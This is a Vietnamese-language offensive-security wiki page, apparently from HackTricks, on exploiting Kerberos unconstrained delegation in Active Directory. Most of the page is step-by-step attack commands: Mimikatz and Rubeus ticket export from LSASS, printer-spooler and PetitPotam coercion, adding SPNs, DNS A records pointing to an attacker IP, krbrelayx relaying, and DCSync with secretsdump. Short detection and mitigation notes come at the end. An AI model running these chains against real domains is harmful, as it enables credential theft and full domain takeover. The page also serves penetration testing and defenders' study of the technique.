# <span class="translation-source-anchor" id="unconstrained-delegation"></span>Ủy quyền không giới hạn

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="unconstrained-delegation-1"></span>Ủy quyền không giới hạn

Đây là một tính năng mà Quản trị viên miền có thể thiết lập cho bất kỳ **Máy tính** nào trong miền. Sau đó, mỗi khi **người dùng đăng nhập** vào Máy tính, **bản sao TGT** của người dùng đó sẽ được DC cung cấp **kèm trong TGS** và **lưu trong bộ nhớ của LSASS**. Vì vậy, nếu có quyền Quản trị viên trên máy, bạn sẽ có thể **trích xuất các vé và mạo danh người dùng** trên bất kỳ máy nào.

Vì vậy, nếu quản trị viên miền đăng nhập vào một Máy tính đã bật tính năng "Ủy quyền không giới hạn" và bạn có quyền quản trị cục bộ trên máy đó, bạn sẽ có thể trích xuất vé và mạo danh Quản trị viên miền ở bất kỳ đâu (leo thang đặc quyền trong miền).

Bạn có thể **tìm các đối tượng Máy tính có thuộc tính này** bằng cách kiểm tra xem thuộc tính [userAccountControl](<https://msdn.microsoft.com/en-us/library/ms680832(v=vs.85).aspx>) có chứa [ADS_UF_TRUSTED_FOR_DELEGATION](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>) hay không. Bạn có thể thực hiện việc này bằng bộ lọc LDAP ‘(userAccountControl:1.2.840.113556.1.4.803:=524288)’, đây là cách powerview thực hiện:

```bash
# List unconstrained computers
## Powerview
## A DCs always appear and might be useful to attack a DC from another compromised DC from a different domain (coercing the other DC to authenticate to it)
Get-DomainComputer –Unconstrained –Properties name
Get-DomainUser -LdapFilter '(userAccountControl:1.2.840.113556.1.4.803:=524288)'

## ADSearch
ADSearch.exe --search "(&(objectCategory=computer)(userAccountControl:1.2.840.113556.1.4.803:=524288))" --attributes samaccountname,dnshostname,operatingsystem

# Export tickets with Mimikatz
## Access LSASS memory
privilege::debug
sekurlsa::tickets /export #Recommended way
kerberos::list /export #Another way

# Monitor logins and export new tickets
## Doens't access LSASS memory directly, but uses Windows APIs
Rubeus.exe dump
Rubeus.exe monitor /interval:10 [/filteruser:<username>] #Check every 10s for new TGTs
```

Nạp vé của Administrator (hoặc người dùng mục tiêu) vào bộ nhớ bằng **Mimikatz** hoặc **Rubeus để thực hiện** [**Pass the Ticket**](pass-the-ticket.md).\
Thông tin thêm: [https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/](https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/)<sup>[[2]](#references)</sup>\
[**Tìm hiểu thêm về ủy quyền không giới hạn trên ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-unrestricted-kerberos-delegation)<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="force-authentication"></span>**Buộc xác thực**

Nếu kẻ tấn công có thể **xâm nhập một máy tính được phép sử dụng "Ủy quyền không giới hạn"**, hắn có thể **lừa** **máy chủ in** **tự động đăng nhập** vào máy đó, **lưu TGT** trong bộ nhớ của máy chủ.\
Sau đó, kẻ tấn công có thể thực hiện **tấn công Pass the Ticket để mạo danh** tài khoản máy tính của máy chủ in.

Để khiến máy chủ in đăng nhập vào bất kỳ máy nào, bạn có thể dùng [**SpoolSample**](https://github.com/leechristensen/SpoolSample):

```bash
.\SpoolSample.exe <printmachine> <unconstrinedmachine>
```

Nếu TGT thuộc về bộ điều khiển miền, bạn có thể thực hiện [**tấn công DCSync**](acl-persistence-abuse/index.html#dcsync) và lấy tất cả các giá trị băm từ DC.\
[**Tìm hiểu thêm về cuộc tấn công này trên ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-dc-print-server-and-kerberos-delegation)<sup>[[10]](#references)</sup>

Tìm hiểu các cách khác để **buộc xác thực:**


{{#ref}}
printers-spooler-service-abuse.md
{{#endref}}

Mọi kỹ thuật cưỡng ép khác khiến nạn nhân xác thực bằng **Kerberos** với máy chủ ủy quyền không giới hạn của bạn đều có thể dùng được. Trong các môi trường hiện đại, điều này thường đồng nghĩa với việc thay luồng PrinterBug cổ điển bằng **PetitPotam**, **DFSCoerce**, **ShadowCoerce**, **MS-EVEN** hoặc kỹ thuật cưỡng ép dựa trên **WebClient/WebDAV**, tùy thuộc vào bề mặt RPC nào có thể truy cập.

### <span class="translation-source-anchor" id="abusing-a-userservice-account-with-unconstrained-delegation"></span>Lạm dụng tài khoản người dùng/dịch vụ có ủy quyền không giới hạn

Ủy quyền không giới hạn **không chỉ giới hạn ở các đối tượng máy tính**. Tài khoản **người dùng/dịch vụ** cũng có thể được cấu hình với thuộc tính `TRUSTED_FOR_DELEGATION`. Trong trường hợp đó, yêu cầu thực tế là tài khoản phải nhận được vé dịch vụ Kerberos cho một **SPN thuộc sở hữu của nó**.

Điều này dẫn đến 2 hướng tấn công rất phổ biến:

1. Bạn chiếm được mật khẩu/hash của **tài khoản người dùng** được cấu hình ủy quyền không hạn chế, sau đó **thêm SPN** vào chính tài khoản đó.
2. Tài khoản đã có một hoặc nhiều SPN, nhưng một trong số đó trỏ đến **tên máy chủ cũ/đã ngừng hoạt động**; chỉ cần tạo lại **bản ghi DNS A** bị thiếu là đủ để chiếm quyền luồng xác thực mà không cần sửa đổi tập SPN.<sup>[[8]](#references)</sup>

Quy trình Linux tối giản:

```bash
# 1) Find unconstrained-delegation users and their SPNs
Get-DomainUser -LdapFilter '(userAccountControl:1.2.840.113556.1.4.803:=524288)' -Properties serviceprincipalname | ? {$_.serviceprincipalname}
findDelegation.py -target-domain <DOMAIN_FQDN> <DOMAIN>/<USER>:'<PASS>'

# 2) If needed, add a listener SPN to the compromised unconstrained user
python3 addspn.py -u '<DOMAIN>\\svc_kud' -p '<PASS>' \
  -s 'HOST/kud-listener.<DOMAIN_FQDN>' --target-type samname <DC_IP>

# 3) Make the hostname resolve to your attacker box
python3 dnstool.py -u '<DOMAIN>\\svc_kud' -p '<PASS>' \
  -r 'kud-listener.<DOMAIN_FQDN>' -a add -t A -d <ATTACKER_IP> <DC_IP>

# 4) Start krbrelayx with the unconstrained user's Kerberos material
#    For user accounts, the salt is usually UPPERCASE_REALM + samAccountName
python3 krbrelayx.py --krbsalt '<DOMAIN_FQDN_UPPERCASE>svc_kud' --krbpass '<PASS>' -dc-ip <DC_IP>

# 5) Coerce the DC/target server to authenticate to the SPN you own
python3 printerbug.py '<DOMAIN>/svc_kud:<PASS>'@<DC_FQDN> kud-listener.<DOMAIN_FQDN>
# Or swap the coercion primitive for PetitPotam / DFSCoerce / Coercer if needed

# 6) Reuse the captured ccache for DCSync or lateral movement
KRB5CCNAME=DC1\\$@<DOMAIN_FQDN>_krbtgt@<DOMAIN_FQDN>.ccache \
  secretsdump.py -k -no-pass -just-dc <DOMAIN_FQDN>/ -dc-ip <DC_IP>
```

Notes:

- Cách này đặc biệt hữu ích khi principal được cấu hình ủy quyền không hạn chế là một **tài khoản dịch vụ** và bạn chỉ có thông tin xác thực của tài khoản đó, chứ không có quyền thực thi mã trên máy đã tham gia miền.
- Nếu người dùng mục tiêu đã có **SPN cũ**, tạo lại **bản ghi DNS** tương ứng có thể ít gây chú ý hơn việc ghi SPN mới vào AD.
- Các kỹ thuật khai thác gần đây tập trung vào Linux sử dụng `addspn.py`, `dnstool.py`, `krbrelayx.py` và một phương thức cưỡng ép xác thực; bạn không cần truy cập máy Windows nào để hoàn tất chuỗi này.

### <span class="translation-source-anchor" id="abusing-unconstrained-delegation-with-an-attacker-created-computer"></span>Lạm dụng ủy quyền không hạn chế bằng máy tính do kẻ tấn công tạo

Các miền hiện đại thường có `MachineAccountQuota > 0` (mặc định là 10), cho phép mọi principal đã xác thực tạo tối đa N đối tượng máy tính. Nếu bạn cũng có đặc quyền token `SeEnableDelegationPrivilege` (hoặc quyền tương đương), bạn có thể đặt máy tính vừa tạo ở trạng thái được tin cậy cho ủy quyền không hạn chế và thu thập TGT gửi đến từ các hệ thống có đặc quyền.<sup>[[1]](#references)</sup>

Quy trình tổng quát:

1) Tạo một máy tính mà bạn kiểm soát

```bash
# Impacket addcomputer.py (any authenticated user if MachineAccountQuota > 0)
addcomputer.py -computer-name <FAKEHOST> -computer-pass '<Strong.Passw0rd>' -dc-ip <DC_IP> <DOMAIN>/<USER>:'<PASS>'
```

2) Đảm bảo tên máy chủ giả có thể được phân giải trong miền

```bash
# krbrelayx dnstool.py - add an A record for the host FQDN to point to your listener IP
python3 dnstool.py -u '<DOMAIN>\\<FAKEHOST>$' -p '<Strong.Passw0rd>' \
  --action add --record <FAKEHOST>.<DOMAIN_FQDN> --type A --data <ATTACKER_IP> \
  -dns-ip <DC_IP> <DC_FQDN>
```

3) Bật ủy quyền không hạn chế trên máy tính do kẻ tấn công kiểm soát

```bash
# Requires SeEnableDelegationPrivilege (commonly held by domain admins or delegated admins)
# BloodyAD example
bloodyAD -d <DOMAIN_FQDN> -u <USER> -p '<PASS>' --host <DC_FQDN> add uac '<FAKEHOST>$' -f TRUSTED_FOR_DELEGATION
```

Lý do cách này hiệu quả: với ủy quyền không hạn chế, LSA trên máy tính bật ủy quyền sẽ lưu vào bộ nhớ đệm các TGT gửi đến. Nếu bạn lừa DC hoặc máy chủ có đặc quyền xác thực với máy chủ giả của mình, TGT của máy đó sẽ được lưu và có thể xuất ra.

4) Khởi chạy krbrelayx ở chế độ xuất và chuẩn bị dữ liệu Kerberos

```bash
# Older labs often use RC4/NT hashes, but modern domains frequently negotiate AES for machine accounts.
# Prefer supplying the AES key directly, or derive it from the known password+salt if needed.
python3 krbrelayx.py --aesKey <AES256_KEY> -dc-ip <DC_IP>

# Alternative if you know the password and correct Kerberos salt:
python3 krbrelayx.py --krbpass '<Strong.Passw0rd>' --krbsalt '<CASE_SENSITIVE_SALT>' -dc-ip <DC_IP>
```

5) Cưỡng ép DC/máy chủ xác thực với máy chủ giả của bạn

```bash
# netexec (CME fork) coerce_plus module supports multiple coercion vectors
# Common options: METHOD=PrinterBug|PetitPotam|DFSCoerce|MSEven
netexec smb <DC_FQDN> -u '<FAKEHOST>$' -p '<Strong.Passw0rd>' -M coerce_plus -o LISTENER=<FAKEHOST>.<DOMAIN_FQDN> METHOD=PrinterBug
```

krbrelayx sẽ lưu các tệp ccache khi một máy xác thực, ví dụ:

```
Got ticket for DC1$@DOMAIN.TLD [krbtgt@DOMAIN.TLD]
Saving ticket in DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache
```

6) Dùng TGT máy của DC đã thu thập để thực hiện DCSync

```bash
# Create a krb5.conf for the realm (netexec helper)
netexec smb <DC_FQDN> --generate-krb5-file krb5.conf
sudo tee /etc/krb5.conf < krb5.conf

# Use the saved ccache to DCSync (netexec helper)
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  netexec smb <DC_FQDN> --use-kcache --ntds

# Alternatively with Impacket (Kerberos from ccache)
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  secretsdump.py -just-dc -k -no-pass <DOMAIN>/ -dc-ip <DC_IP>
```

Ghi chú và yêu cầu:

- `MachineAccountQuota > 0` cho phép tạo máy tính mà không cần đặc quyền; nếu không, bạn cần có quyền cụ thể.
- Đặt `TRUSTED_FOR_DELEGATION` trên máy tính yêu cầu `SeEnableDelegationPrivilege` (hoặc quyền quản trị miền).
- Đảm bảo phân giải tên cho máy chủ giả của bạn (bản ghi DNS A) để DC có thể truy cập máy chủ đó bằng FQDN.
- Việc cưỡng ép cần có một vector khả thi (PrinterBug/MS-RPRN, EFSRPC/PetitPotam, DFSCoerce, MS-EVEN, v.v.). Nếu có thể, hãy vô hiệu hóa các vector này trên DC.
- Nếu tài khoản nạn nhân được đánh dấu là **"Tài khoản nhạy cảm và không thể ủy quyền"** hoặc là thành viên của **Protected Users**, TGT được chuyển tiếp sẽ không được đưa vào vé dịch vụ, vì vậy chuỗi này sẽ không thu được TGT có thể tái sử dụng.<sup>[[9]](#references)</sup>
- Nếu **Credential Guard** được bật trên máy khách/máy chủ xác thực, Windows sẽ chặn **ủy quyền Kerberos không giới hạn**, khiến các đường dẫn cưỡng ép vốn hợp lệ có thể thất bại từ góc độ của người vận hành.

Ý tưởng phát hiện và tăng cường bảo mật:

- Cảnh báo khi có Event ID 4741 (tạo tài khoản máy tính) và 4742/4738 (thay đổi tài khoản máy tính/người dùng) khi UAC `TRUSTED_FOR_DELEGATION` được đặt.
- Theo dõi các bản ghi DNS A được thêm bất thường trong vùng miền.
- Theo dõi mức tăng đột biến của 4768/4769 từ các máy chủ không mong đợi và các yêu cầu xác thực của DC đến máy chủ không phải DC.
- Giới hạn `SeEnableDelegationPrivilege` ở mức tối thiểu, đặt `MachineAccountQuota=0` khi khả thi và tắt Print Spooler trên các DC. Bắt buộc ký LDAP và liên kết kênh.

### <span class="translation-source-anchor" id="mitigation"></span>Giảm thiểu

- Giới hạn đăng nhập DA/Admin vào các dịch vụ cụ thể
- Đặt thuộc tính "Tài khoản nhạy cảm và không thể ủy quyền" cho các tài khoản có đặc quyền.

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [HTB: Delegate — thông tin xác thực SYSVOL → Kerberoast có mục tiêu → Ủy quyền không giới hạn → DCSync để giành DA](https://0xdf.gitlab.io/2025/09/12/htb-delegate.html)
- [2] [harmj0y – S4U2Pwnage](https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/)
- [3] [ired.team – Chiếm quyền miền thông qua ủy quyền không hạn chế](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-unrestricted-kerberos-delegation)
- [4] [krbrelayx](https://github.com/dirkjanm/krbrelayx)
- [5] [Impacket addcomputer.py](https://github.com/fortra/impacket)
- [6] [BloodyAD](https://github.com/CravateRouge/bloodyAD)
- [7] [netexec (nhánh rẽ của CME)](https://github.com/Pennyw0rth/NetExec)
- [8] [Praetorian – Ủy quyền không giới hạn trong Active Directory](https://www.praetorian.com/blog/unconstrained-delegation-active-directory/)
- [9] [Microsoft Learn – Nhóm bảo mật Người dùng được bảo vệ](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/protected-users-security-group)
- [10] [ired.team – Chiếm quyền miền thông qua máy chủ in DC và ủy quyền Kerberos](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-dc-print-server-and-kerberos-delegation)

{{#include ../../banners/hacktricks-training.md}}
